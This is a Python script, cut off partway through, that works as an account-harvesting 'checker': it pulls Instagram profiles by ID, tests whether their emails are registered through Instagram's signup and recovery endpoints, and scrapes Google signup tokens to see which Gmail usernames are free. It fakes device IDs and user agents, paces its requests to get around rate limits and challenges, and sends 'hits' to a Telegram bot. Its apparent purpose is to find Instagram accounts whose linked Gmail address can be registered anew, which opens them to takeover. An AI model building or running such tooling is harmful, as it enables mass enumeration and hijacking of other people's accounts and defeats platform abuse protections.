import sys
import os
import time
import random
import json
import re
import requests
from requests.adapters import HTTPAdapter
import threading
import uuid
import secrets
import base64
import httpx
from datetime import datetime
from html import escape as html_escape
from concurrent.futures import ThreadPoolExecutor
from user_agent import generate_user_agent

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TL_FILE = os.environ.get("TL_FILE") or os.path.join(BASE_DIR, "tl.txt")
HITS_FILE = os.environ.get("HITS_FILE") or os.path.join(BASE_DIR, "hits.txt")

# Telegram config: bot token comes ONLY from Render env (TG_BOT_TOKEN). Never hardcoded.
DEFAULT_TG_CHAT_ID = "6021047784"
API_BASE = (os.environ.get("TG_API_BASE") or "https://api.telegram.org").rstrip("/")


def env_int(name, default, lo=1, hi=10000):
    try:
        v = int(str(os.environ.get(name, default)).strip())
    except Exception:
        v = int(default)
    return max(lo, min(hi, v))


def env_flag(name, default=True):
    raw = os.environ.get(name)
    if raw is None or str(raw).strip() == "":
        return default
    return str(raw).strip().lower() in ("1", "true", "yes", "on", "y", "enable", "enabled")


def env_float(name, default, lo=0.1, hi=1000.0):
    try:
        v = float(str(os.environ.get(name, default)).strip())
    except Exception:
        v = float(default)
    return max(lo, min(hi, v))


class AdaptiveGate:
    """Global request pacer + exponential cooldown when the target throttles.

    Threads reserve evenly spaced slots (one slot every 1/rps seconds) so 250
    workers never burst at the same instant. On 429/401/403/challenge every
    thread pauses for a cooldown that doubles 5s -> 10s -> ... up to 120s.
    """

    def __init__(self, rps, base_cooldown=5.0, max_cooldown=120.0):
        self._lock = threading.Lock()
        self._interval = 1.0 / max(0.5, float(rps))
        self._next_slot = 0.0
        self._cooldown_until = 0.0
        self._fail_streak = 0
        self._base = float(base_cooldown)
        self._max = float(max_cooldown)
        self.throttle_hits = 0

    @property
    def rps(self):
        return 1.0 / self._interval

    def wait(self):
        """Block until this thread's paced slot (or until global cooldown ends)."""
        while True:
            with self._lock:
                now = time.monotonic()
                if now < self._cooldown_until:
                    reserved = None
                    sleep_for = self._cooldown_until - now
                else:
                    slot = max(now, self._next_slot)
                    self._next_slot = slot + self._interval
                    reserved = slot
                    sleep_for = slot - now
            if reserved is None:
                time.sleep(min(max(0.05, sleep_for), 1.0))
                continue
            while True:
                remaining = reserved - time.monotonic()
                if remaining > 0:
                    time.sleep(min(remaining, 1.0))
                    continue
                with self._lock:
                    still_blocked = time.monotonic() < self._cooldown_until
                if still_blocked:
                    break
                return

    def success(self):
        with self._lock:
            if self._fail_streak and time.monotonic() >= self._cooldown_until:
                self._fail_streak -= 1

    def throttle(self):
        with self._lock:
            now = time.monotonic()
            self.throttle_hits += 1
            if now >= self._cooldown_until:
                self._fail_streak += 1
                cooldown = min(self._max, self._base * (2 ** (self._fail_streak - 1)))
                cooldown *= random.uniform(0.9, 1.15)
                self._cooldown_until = now + cooldown
            return max(0.0, self._cooldown_until - now)

    def cooldown_left(self):
        with self._lock:
            return max(0.0, self._cooldown_until - time.monotonic())


THREAD_LOCAL = threading.local()


def tls_session(name, pool_size=2):
    """One keep-alive requests.Session per (thread, name) so TLS handshakes are reused."""
    sessions = getattr(THREAD_LOCAL, "sessions", None)
    if sessions is None:
        sessions = {}
        THREAD_LOCAL.sessions = sessions
    sess = sessions.get(name)
    if sess is None:
        sess = requests.Session()
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size)
        sess.mount("https://", adapter)
        sess.mount("http://", adapter)
        sessions[name] = sess
    return sess


EXPIRY_DATE = datetime(2027, 12, 13, 23, 59, 59)
if datetime.now() > EXPIRY_DATE:
    os.system('cls' if os.name == 'nt' else 'clear')
    print("\033[1;91m==================================================")
    print("  [X] TOOL EXPIRED!")
    print("  [X] Please contact the tool owner for a new version.")
    print("==================================================\033[0m")
    sys.exit()

MIN_FOLLOWERS = env_int("MIN_FOLLOWERS", 5, 0, 1000000)
THREADS = env_int("THREADS", 250, 1, 2000)
TG_SEND_GOOD = env_flag("TG_SEND_GOOD", True)
IG_RPS = env_float("IG_RPS", 10.0, 0.5, 200.0)
IG_GATE = AdaptiveGate(IG_RPS)

R = "\033[0m"
W = "\033[1;97m"
G = "\033[1;92m"
C = "\033[1;96m"
Y = "\033[1;93m"
M = "\033[1;95m"
B = "\033[1;94m"
RED = "\033[1;91m"
GRAY = "\033[38;5;240m"
CYAN = "\033[38;5;51m"
PURPLE = "\033[38;5;201m"
GREEN = "\033[38;5;46m"
ORANGE = "\033[38;5;208m"
PINK = "\033[38;5;213m"
GOLD = "\033[38;5;226m"
BRED = "\033[38;5;196m"
CB = "\033[1m"

BANNER = """
\033[38;5;213m
⠀⠀⠀⠠⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠸⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⠙⠢⡀⠀⠀⠀⠀⠀⠀⠤⡲⠫⣹⠀⠀
⢠⠀⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣣⠀⢌⢂⠀⠀⠀⣰⠎⠁⠀⠀⡌⠀⠀
⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡧⡀⠀⠹⣇⠀⣰⠃⠀⠀⠀⠘⠐⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⡟⠀⠀⠀⠀⠀⠈⡘⡦⣀⠈⢶⠓⠂⠀⢀⣠⣖⡁⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢣⠀⠀⠀⢨⡀⠀⠀⠀⠀⢰⠹⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⠿⠀⠀⠀⠀⠀⠀⠳⣄⠀⡆⠘⢆⠀⠀⠀⢀⡆⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠛⠀⠀⠈⠙⠦⠴⠃⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡎⠒⠵⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⡠⢇⠁⠈⢺⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠛⣿⠗⠂
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣏⠀⠀⠀⠐⣆⠀⠀⠀⠀⠀⠀⢀⣀⠀⠀⠀⠀⠀⠁⠀⠀
⠀⠀⠀⠀⠀⠀⠀⡤⠔⠺⢦⢀⠀⠀⢡⠀⠀⣀⠀⠀⠹⢡⠾⠁⠀⠀⠀⠀⠀⠀⣤
⠀⠀⠀⠀⠀⠀⠸⡁⠂⠒⠀⠉⠃⠀⣸⠤⠊⠀⢀⡴⠘⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠰⠆⠀⠀⠀⠀⢣⡀⠀⡀⢀⣀⡴⠃⢲⠒⠒⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠈⠛⠒⠒⢉⠌⢑⣊⠜⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣠⠀⠀⠀⠀⠀⠀⠺⠚⠁⠀⠀⠀⠀⠀⠀⠀⠀⣴⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢲⡿⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢹⡟⠓⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠈⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠁⠀⠀⠀⠀⠀⠀⠀⠀
\033[0m
"""

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def boot():
    clear_screen()
    print(BANNER)
    steps = [
        ("Initializing Neural Core", CYAN),
        ("Loading API Modules", PURPLE),
        ("Preparing Dual Engine", ORANGE),
        ("Engine Ready", GREEN),
    ]
    for step, color in steps:
        spin = ["◐", "◓", "◑", "◒"]
        for i in range(8):
            sys.stdout.write(f"\r  {color}{spin[i % 4]}{R} {W}{step}{R}   ")
            sys.stdout.flush()
            time.sleep(0.03)
        sys.stdout.write(f"\r  {GREEN}[OK]{R} {W}{step}{R}      \n")
        sys.stdout.flush()
    time.sleep(0.4)

boot()

print(CYAN + "  ╭─[" + W + " auto config " + CYAN + "]")
print(CYAN + "  ├─►" + W + " loading config...".ljust(50) + R, end="")
time.sleep(0.8)
print(" " + GREEN + "[OK]" + R)

print(CYAN + "  ├─►" + W + " auto starting engine...".ljust(50) + R, end="")
time.sleep(0.8)
print(" " + GREEN + "[OK]" + R)


hits = 0
good = 0
bad = 0
checked = 0
fetched = 0
skipped = 0
ig_reqs = 0
ig_errs = 0
start_ts = time.time()
_display_lock = threading.Lock()
_file_lock = threading.Lock()

def format_uptime():
    sec = int(time.time() - start_ts)
    m, s = divmod(sec, 60)
    h, m = divmod(m, 60)
    return f"{h:02d}:{m:02d}:{s:02d}"

def display():
    with _display_lock:
        stats_line = (
            f"\r{CYAN}┃ {GOLD}✦ {W}{format_uptime()} "
            f"{CYAN}┃ {G}✦ CHECKED:{W}{checked} "
            f"{CYAN}┃ {GREEN}✦ GOOD:{W}{good} "
            f"{CYAN}┃ {GOLD}✦ HITS:{W}{hits} "
            f"{CYAN}┃ {BRED}✦ BAD:{W}{bad} {CYAN}┃   "
        )
        sys.stdout.write(stats_line)
        sys.stdout.flush()


def stats_snapshot():
    with _display_lock:
        return {
            "checked": checked,
            "good": good,
            "hits": hits,
            "bad": bad,
            "fetched": fetched,
            "skipped": skipped,
            "ig_reqs": ig_reqs,
            "ig_errs": ig_errs,
            "throttles": IG_GATE.throttle_hits,
            "cooldown": IG_GATE.cooldown_left(),
        }


def build_stats_message():
    s = stats_snapshot()
    return (
        "📊 <b>FLASH STATS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ <b>Uptime</b>   : <code>{format_uptime()}</code>\n"
        f"🧵 <b>Threads</b>  : <code>{THREADS}</code>\n"
        f"🎚 <b>IG Rate</b>  : <code>{IG_RPS:g}/s</code> | <b>cool</b> <code>{s['cooldown']:.0f}s</code>\n"
        f"👤 <b>Profiles</b> : <code>{s['fetched']}</code>\n"
        f"⏭ <b>Skipped</b>  : <code>{s['skipped']}</code>\n"
        f"🔎 <b>Checked</b>  : <code>{s['checked']}</code>\n"
        f"✅ <b>Good</b>     : <code>{s['good']}</code>\n"
        f"🎯 <b>Hits</b>     : <code>{s['hits']}</code>\n"
        f"❌ <b>Bad</b>      : <code>{s['bad']}</code>\n"
        f"🛰 <b>IG Req</b>   : <code>{s['ig_reqs']}</code> | <b>Err</b> <code>{s['ig_errs']}</code> | <b>Throttle</b> <code>{s['throttles']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "<i>Good = IG email exists • Hit = Gmail available</i>"
    )

class GoogleEngine:
    def __init__(self):
        self.yy = 'azertyuiopmlkjhgfdsqwxcvbn'
        self._tl_lock = threading.Lock()
        threading.Thread(target=self._refresh_token, daemon=True).start()

    def _generate_ua(self):
        return generate_user_agent()

    def _refresh_token(self):
        while True:
            try:
                n1 = ''.join(random.choice(self.yy) for _ in range(random.randrange(6, 9)))
                n2 = ''.join(random.choice(self.yy) for _ in range(random.randrange(3, 9)))
                host = ''.join(random.choice(self.yy) for _ in range(random.randrange(15, 30)))

                headers = {
                    "accept": "*/*",
                    "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                    "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                    "google-accounts-xsrf": "1",
                    "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "user-agent": self._generate_ua(),
                }

                res1 = requests.get(
                    'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB',
                    headers=headers, timeout=15
                )
                tok = re.search(
                    r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',
                    res1.text
                )
                if tok:
                    tl = tok.group(2)
                    cookies = {'__Host-GAPS': host}
                    headers2 = {
                        'authority': 'accounts.google.com',
                        'accept': '*/*',
                        'accept-language': 'en-US,en;q=0.9',
                        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                        'google-accounts-xsrf': '1',
                        'origin': 'https://accounts.google.com',
                        'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
                        'user-agent': self._generate_ua(),
                    }
                    data = {
                        'f.req': f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                        'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
                    }
                    response = requests.post(
                        'https://accounts.google.com/_/signup/validatepersonaldetails',
                        cookies=cookies,
                        headers=headers2,
                        data=data,
                        timeout=15
                    )
                    if '",null,"' in response.text:
                        tl = response.text.split('",null,"')[1].split('"')[0]
                    host = response.cookies.get('__Host-GAPS', host)
                    with self._tl_lock:
                        with open(TL_FILE, 'w', encoding='utf-8') as f:
                            f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(10, 30))
                    continue
            except Exception:
                pass

            try:
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en',
                    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                    'origin': 'https://accounts.google.com',
                    'referer': 'https://accounts.google.com/',
                    'user-agent': self._generate_ua(),
                    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
                    'x-same-domain': '1',
                    'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
                    'sec-ch-ua-mobile': '?0',
                    'sec-ch-ua-platform': '"Windows"',
                }
                params = {
                    'rpcids': 'NHJMOd',
                    'source-path': '/lifecycle/steps/signup/username',
                    'hl': 'en'
                }
                fake_email = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz1234567890.', k=random.randint(16, 26)))
                data = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{fake_email}%5C%22%2C0%2C0%2C1%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C17359%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D'
                response = requests.post(
                    'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                    params=params, headers=headers, data=data, timeout=15
                )
                tl_match = re.search(r'"TL:([^"]+)"', response.text)
                if tl_match:
                    tl = tl_match.group(1)
                    host = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(15, 30)))
                    with self._tl_lock:
                        with open(TL_FILE, 'w', encoding='utf-8') as f:
                            f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(10, 30))
                    continue
            except Exception:
                pass

            time.sleep(random.uniform(5, 15))

    def check_availability(self, email):
        if '@' in email:
            email = email.split('@')[0]

        for _ in range(3):
            try:
                with self._tl_lock:
                    with open(TL_FILE, 'r', encoding='utf-8') as f:
                        line = f.read().strip()
                if not line or '//' not in line:
                    time.sleep(2)
                    continue
                tl, host = line.split('//', 1)
            except Exception:
                time.sleep(2)
                continue

            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={tl}',
                'user-agent': generate_user_agent(),
            }
            params = {'TL': tl}
            data = (
                f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F'
                f'&ddm=0&flowEntry=SignUp&service=mail&theme=mn'
                f'&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D'
                f'&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888'
                f'&cookiesDisabled=false'
                f'&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D'
                f'&gmscoreversion=undefined&flowName=GlifWebSignIn&'
            )

            try:
                sess = tls_session("google", 2)
                sess.cookies.clear()
                response = sess.post(
                    'https://accounts.google.com/_/signup/usernameavailability',
                    params=params,
                    cookies=cookies,
                    headers=headers,
                    data=data,
                    timeout=10
                )
                txt = response.text or ""
                if '"gf.uar",1' in txt:
                    return 'good'
                if '"er",null,null,null,null,400' in txt or '"er",null,null,null,null,401' in txt or response.status_code == 401:
                    time.sleep(1)
                    continue
                return 'bad'
            except Exception:
                return 'bad'

        return 'bad'

class InstagramEngine:
    def __init__(self):
        self.session = requests.Session()
        pool_size = max(20, THREADS + 16)
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size)
        self.session.mount("https://", adapter)
        self.session.mount("http://", adapter)
        self.csrf = None
        self.lsd = None
        self.doc_id = "26672929172408668"
        self.lock = threading.Lock()
        self._fetch_lock = threading.Lock()

    def _ensure_tokens(self):
        global ig_errs
        with self.lock:
            if self.csrf and self.lsd:
                return True
        with self._fetch_lock:
            with self.lock:
                if self.csrf and self.lsd:
                    return True
            try:
                headers = {
                    'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
                    'x-ig-app-id': "936619743392459",
                    'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                    'origin': "https://www.instagram.com",
                    'referer': "https://www.instagram.com/",
                }
                IG_GATE.wait()
                response = self.session.get('https://www.instagram.com/', headers=headers, timeout=20)
                if response.status_code in (429, 401, 403):
                    IG_GATE.throttle()
                    with _display_lock:
                        ig_errs += 1
                    return False
                if response.status_code == 200:
                    csrf = response.cookies.get('csrftoken', '')
                    match = re.search(r'"LSD",\[\],\{"token":"([^"]+)"\}', response.text)
                    lsd = match.group(1) if match else None
                    if csrf and lsd:
                        with self.lock:
                            self.csrf = csrf
                            self.lsd = lsd
                        return True
            except Exception:
                pass
            return False

    def _check_bloks(self, email):
        global ig_errs
        url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        device = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        family = str(uuid.uuid4())
        android = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        waterfall = str(uuid.uuid4())

        payload = {
            'params': "{\"client_input_params\":{\"aac\":\"{\\\"aac_init_timestamp\\\":"+ str(int(time.time())) +",\\\"aacjid\\\":\\\""+ str(uuid.uuid4()) +"\\\",\\\"aaccs\\\":\\\""+ secrets.token_urlsafe(32) +"\\\"}\",\"flash_call_permissions_status\":{\"READ_PHONE_STATE\":\"PERMANENTLY_DENIED\",\"READ_CALL_LOG\":\"DENIED\",\"ANSWER_PHONE_CALLS\":\"DENIED\"},\"was_headers_prefill_available\":0,\"network_bssid\":null,\"sfdid\":\"\",\"fetched_email_token_list\":{},\"search_query\":\""+ email +"\",\"auth_secure_device_id\":\"\",\"ig_oauth_token\":[],\"cloud_trust_token\":null,\"was_headers_prefill_used\":0,\"sso_accounts_auth_data\":[],\"encrypted_msisdn\":\"\",\"device_network_info\":null,\"text_input_id\":\"akyuf0:61\",\"zero_balance_state\":null,\"android_build_type\":\"release\",\"accounts_list\":[],\"is_oauth_without_permission\":0,\"ig_android_qe_device_id\":\""+ device +"\",\"gms_incoming_call_retriever_eligibility\":\"client_not_supported\",\"search_screen_type\":\"email_or_username\",\"is_whatsapp_installed\":1,\"lois_settings\":{\"lois_token\":\"\"},\"ig_vetted_device_nonce\":null,\"headers_infra_flow_id\":\"\",\"fetched_email_list\":[]},\"server_params\":{\"event_request_id\":\""+ str(uuid.uuid4()) +"\",\"is_from_logged_out\":0,\"layered_homepage_experiment_group\":null,\"device_id\":\""+ android +"\",\"login_surface\":\"login_home\",\"waterfall_id\":\""+ waterfall +"\",\"INTERNAL__latency_qpl_instance_id\":6.3987980400102E13,\"is_platform_login\":0,\"context_data\":\"\",\"login_entry_point\":\"logged_out\",\"INTERNAL__latency_qpl_marker_id\":36707139,\"family_device_id\":\""+ family +"\",\"offline_experiment_group\":\"caa_iteration_v3_perf_ig_4\",\"access_flow_version\":\"pre_mt_behavior\",\"is_from_logged_in_switcher\":0,\"qe_device_id\":\""+ device +"\"}}",
            'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }
        headers = {
            'User-Agent': "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
            'accept-language': "en-IN, en-US",
            'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
            'x-ig-android-id': android,
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_IN",
            'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
            'x-ig-device-id': device,
            'x-ig-family-device-id': family,
            'x-ig-timezone-offset': str(int(datetime.now().astimezone().utcoffset().total_seconds())),
            'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
            'x-pigeon-rawclienttime': str(time.time()),
            'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
            'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
        }
        try:
            resp = tls_session("ig_bloks", 2).post(url, data=payload, headers=headers, timeout=20)
            if resp.status_code in (429, 401, 403):
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return False
            return email.lower() in (resp.text or "").lower()
        except Exception:
            return False

    def _check_web_create(self, email):
        global ig_errs
        if not self._ensure_tokens():
            return False
        with self.lock:
            csrf = self.csrf
        url = "https://www.instagram.com/api/v1/web/accounts/web_create_ajax/attempt/"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-csrftoken': csrf,
            'x-ig-app-id': '936619743392459',
            'origin': 'https://www.instagram.com',
            'referer': 'https://www.instagram.com/accounts/emailsignup/'
        }
        cookies = {'csrftoken': csrf}
        username = 'testuser_' + str(random.randint(1000, 99999))
        data = {
            'email': email,
            'username': username,
            'first_name': 'Test',
            'password': 'Test@123456'
        }
        try:
            r = self.session.post(url, headers=headers, cookies=cookies, data=data, timeout=10)
            if r.status_code in (429, 401, 403):
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return False
            if r.status_code == 200:
                json_data = r.json()
                if 'email' in json_data.get('errors', {}):
                    return True
            return False
        except Exception:
            return False

    def check_email(self, email):
        if self._check_bloks(email):
            return True
        if self._check_web_create(email):
            return True
        return False

    def get_user_data(self, user_id):
        global ig_reqs, ig_errs
        if not self._ensure_tokens():
            with _display_lock:
                ig_errs += 1
            time.sleep(random.uniform(0.2, 0.5))
            return None
        with self.lock:
            csrf, lsd = self.csrf, self.lsd
        url = "https://www.instagram.com/api/graphql"
        headers = {
            'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            'x-ig-app-id': '936619743392459',
            'x-fb-lsd': lsd,
            'x-csrftoken': csrf,
            'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
            'sec-ch-ua-platform': '"Android"',
            'origin': 'https://www.instagram.com',
            'sec-fetch-site': 'same-origin'
        }
        cookies = {'rur': '"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'}
        variables = {
            "enable_integrity_filters": True,
            "id": str(user_id),
            "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": False,
        }
        payload = {
            'lsd': lsd,
            'fb_api_caller_class': 'RelayModern',
            'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
            'variables': json.dumps(variables),
            'server_timestamps': 'true',
            'doc_id': self.doc_id,
        }
        IG_GATE.wait()
        with _display_lock:
            ig_reqs += 1
        try:
            response = self.session.post(url, headers=headers, data=payload, cookies=cookies, timeout=20)
            status = response.status_code
            if status == 429:
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return None
            if status in (401, 403):
                with self.lock:
                    self.csrf = None
                    self.lsd = None
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return None
            if status != 200:
                with _display_lock:
                    ig_errs += 1
                time.sleep(random.uniform(0.1, 0.3))
                return None
            try:
                body = response.json()
            except Exception:
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return None
            if not isinstance(body, dict):
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return None
            data = body.get('data')
            user = data.get('user') if isinstance(data, dict) else None
            if user and user.get('username'):
                IG_GATE.success()
                return user
            # Missing users reply HTTP 200 with a normal "field_exception" error.
            # Throttles/challenges/login walls look different - detect them:
            low = (response.text or "")[:4000].lower()
            if any(w in low for w in (
                "please wait", "too many requests", "rate limit", "try again later",
                "temporarily blocked", "checkpoint", "challenge_required",
                "require_login", "spam",
            )):
                if any(w in low for w in ("checkpoint", "challenge_required", "require_login")):
                    with self.lock:
                        self.csrf = None
                        self.lsd = None
                IG_GATE.throttle()
                with _display_lock:
                    ig_errs += 1
                return None
            errors = body.get('errors') or []
            if errors and not any(
                "field_exception" in str(e.get('message', '')).lower()
                for e in errors if isinstance(e, dict)
            ):
                with _display_lock:
                    ig_errs += 1
                return None
            IG_GATE.success()
            return None
        except Exception:
            with _display_lock:
                ig_errs += 1
            return None

class ReportManager:
    def __init__(self):
        self.tg_token = None
        self.tg_chat = None
        self._api_base = API_BASE
        self._send_lock = threading.Lock()
        self._session = requests.Session()

    def setup(self):
        chat_id = (os.environ.get("TG_CHAT_ID") or DEFAULT_TG_CHAT_ID).strip()
        bot_token = (os.environ.get("TG_BOT_TOKEN") or "").strip()
        masked = (bot_token.split(":", 1)[0] + ":****") if ":" in bot_token else ("****" if bot_token else "(missing)")
        print(CYAN + "  ╭─[" + W + " telegram setup " + CYAN + "]")
        print(CYAN + "  ├─►" + W + f" chat id   : {chat_id}" + R)
        print(CYAN + "  ├─►" + W + f" bot token : {masked}" + R)
        print(CYAN + "  ╰─►" + W + " done" + R)
        if not chat_id or not bot_token:
            print(RED + "\n  [X] TG_BOT_TOKEN env var is required (set it in Render env)!" + R)
            sys.exit(1)
        self.tg_chat = chat_id
        self.tg_token = bot_token

    def api(self, method, payload=None, retries=5):
